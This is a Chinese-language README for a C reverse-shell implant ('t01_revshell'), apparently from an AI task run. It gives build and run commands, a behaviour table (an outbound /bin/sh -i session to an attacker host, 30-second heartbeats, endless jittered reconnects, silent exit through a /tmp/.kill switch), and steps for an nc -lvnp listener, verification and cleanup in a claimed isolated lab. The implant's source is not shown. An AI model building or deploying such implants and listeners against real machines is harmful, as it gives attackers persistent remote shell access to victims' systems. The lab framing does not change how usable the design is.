# t01_think65536 — 反向 Shell 植入体（C，隔离实验）

**假设：所有步骤均在隔离 VM / 授权实验网段内执行，靶机与外部网络隔离。**

## 1. 构建

```bash
gcc -O2 -Wall -Wextra -o t01_revshell t01_revshell.c
```

可选：编译期覆盖参数（不改源码），用于快速自测：

```bash
gcc -O2 -Wall -Wextra \
    -DHEARTBEAT_SEC=2 -DRECONNECT_BASE_MS=1000 \
    -o t01_revshell_fast t01_revshell.c
```

## 2. 运行

```bash
./t01_revshell                     # 默认 10.10.10.20:4444
./t01_revshell 192.168.56.10 4444  # 覆盖 host / port
```

## 3. 行为清单

| 类别 | 行为 |
|---|---|
| 文件读取 | 检查 `/tmp/.kill` 是否存在：启动前、重连等待中（每 100ms）、会话期间（每 1s） |
| 文件写入 | **无**（不落盘、不写日志、不写 PID 文件） |
| 持久化 | **无**（不修改 cron / systemd / rc.local / profile / bashrc） |
| 出站网络 | TCP 连接 `10.10.10.20:4444`（默认，argv 可覆盖）；连接超时 10s |
| 心跳 | 会话建立后每 30s 发送应用层心跳 `PING\n`（与 shell 输出同一条 TCP 流） |
| 断线重连 | 重连间隔 = 5000ms + 随机抖动 ±500ms，无限重试 |
| 本地端口 | **无**（不 bind / listen，纯出站） |
| 进程模型 | 父进程看门狗 + `/bin/sh -i` 子进程；断线或 shell 退出后杀掉子进程并重连 |
| 权限 | 继承启动用户权限，不做提权（无 setuid、无 sockopt 特权操作） |
| 终止条件 | `/tmp/.kill` 出现 → 静默 `exit(0)`；收到 SIGINT / SIGTERM → 静默退出 |

心跳说明：`PING` 与 shell 的 stdout/stderr 共用 socket，因此 handler 端会在命令回显之间看到独立的 `PING` 行，属预期行为。

## 4. 隔离 VM 测试步骤

拓扑：攻击机 `10.10.10.20`（监听端），靶 VM 运行植入体；两机仅通过 Host-only / 内网互通，靶机无外网出口。

1. **攻击机监听**（二选一）：
   ```bash
   nc -lvnp 4444
   # 或使用本目录的 lab handler（打印连接序号/时间戳，便于看重连）
   python3 lab_listener.py --port 4444
   ```
2. **靶 VM 启动**：编译后运行 `./t01_revshell`；如攻击机 IP 不同，用 `./t01_revshell <ip> <port>` 覆盖。
3. **验证 shell**：在攻击机输入 `id; hostname; pwd`，应看到对应回显。
4. **验证心跳**：`lab_listener.py` 每约 30s 打印一行 `PING`；`nc` 下同样能看到 `PING` 行。
5. **验证重连**：攻击机 Ctrl-C 断开监听后重新监听，靶机应在约 5s（±0.5s）后重新连入；重复 2–3 次，handler 端连接序号应递增。
6. **验证 kill switch（会话中）**：靶 VM 执行 `touch /tmp/.kill`，应在 ≤1s 内静默退出，攻击机连接随之断开；`pgrep -af t01_revshell` 无残留。
7. **验证 kill switch（启动前）**：
   ```bash
   touch /tmp/.kill
   ./t01_revshell; echo "exit=$?"     # 应立即返回 exit=0，且不产生任何 TCP 连接
   rm -f /tmp/.kill
   ```
8. **验证无持久化**：`crontab -l`、`systemctl list-units | grep -i t01`、`ls -l /etc/rc.local ~/.bashrc` 均无植入体相关改动；`ls -l /proc/<pid>/fd` 仅见 socket/终端等常规 fd。

## 5. 清理命令

靶 VM：

```bash
touch /tmp/.kill                 # 触发静默退出
sleep 1
pkill -f t01_revshell || true    # 兜底
rm -f /tmp/.kill t01_revshell t01_revshell_fast
```

攻击机：Ctrl-C 停止 `nc` / `lab_listener.py`。

植入体本身不写文件、不装持久化，清理仅需删除二进制与 `/tmp/.kill`。

## 6. 本地快速自测（可选）

```bash
# 终端 A
python3 lab_listener.py --host 127.0.0.1 --port 45999

# 终端 B（缩短心跳/重连便于观察）
gcc -O2 -DHEARTBEAT_SEC=2 -DRECONNECT_BASE_MS=1000 -o /tmp/t01_fast t01_revshell.c
/tmp/t01_fast 127.0.0.1 45999
```

## 7. 文件清单

| 文件 | 说明 |
|---|---|
| `t01_revshell.c` | 植入体源码（单文件，无第三方依赖，libc 即可） |
| `lab_listener.py` | 隔离实验用 handler（lab-only，非交付植入体组成部分） |
| `README.md` | 本文件：行为清单 / 测试步骤 / 编译与清理 |
